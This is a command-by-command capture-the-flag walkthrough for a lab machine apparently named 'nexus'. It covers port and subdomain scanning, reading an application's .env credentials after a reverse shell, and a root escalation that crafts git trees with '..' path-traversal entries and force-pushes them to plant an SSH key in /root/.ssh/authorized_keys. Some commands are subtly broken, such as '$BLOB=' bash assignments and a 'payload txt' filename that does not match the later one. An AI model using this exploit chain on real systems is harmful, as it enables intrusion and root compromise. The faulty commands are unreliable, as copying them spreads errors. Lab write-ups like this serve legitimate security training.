# Searching for open ports.
nmap -sV [ip]
# Task 1 solved.

# Searching for manager email.
# Tip: Has to add Host, otherwise, you cannot access to the HTML.
curl -s -L -H "Host: nexus.htb" http://[ip]/ | grep -Eoi '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' | sort -u
# Task 2 solved.

wfuzz -c --hw 10 -Z -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -H "Host: FUZZ.[host]" http://[ip]
# Task 3 solved.

# Accesing to [task 3] and look at commits to find the answer.
# Task 4 solved.

# Accessing billing with [task 2] and [task 4] credentials.
# Check profile.
# Task 5 solved.

# Investigate on NVD.
# Task 6 solved.

# Use burp to exploit [task 6].
# Do a reverse shell.
cat /var/www/krayin/.env
# Task 7 solved.

# Access via ssh with the user and pass captured.
# Flag captured.

# On user ssh.
systemctl list-timers --all
# Task 8 solved.

# Create public and private keys.
ssh-keygen -t rsa -f id -N ""

# Create payload.
cat id.pub > payload txt

# Create a repo.
git init malware-repo
cd malware-repo/

# Create the tree to exploit the service.
$BLOB=$(git hash-object -w ../payload.txt)
$S1=$(printf '100644 blob %s\tauthorized_keys\n' "$BLOB" | git mktree)
$S2=$(printf '040000 tree %s\t.ssh\n' "$S1" | git mktree)
$S3=$(printf '040000 tree %s\troot\n' "$S2" | git mktree)
$S4=$(printf '040000 tree %s\t..\n' "$S3" | git mktree)
$S5=$(printf '040000 tree %s\t..\n' "$S4" | git mktree)
$S6=$(printf '040000 tree %s\t..\n' "$S5" | git mktree)
$S7=$(printf '040000 tree %s\t..\n' "$S6" | git mktree)
$S8=$(printf '040000 tree %s\t..\n' "$S7" | git mktree)

# Commit the exploit.
$COMMIT=$(git commit-tree $S8 -m "exploit")
# Point the local branch to our commit.
git update-ref refs/heads/master $COMMIT
# Send the commit.
git push origin master --force

# On users ssh to verify if the exploit worked.
tail -f /var/log/template-sync.log

ssh -i id root@[ip]
# Root flag captured.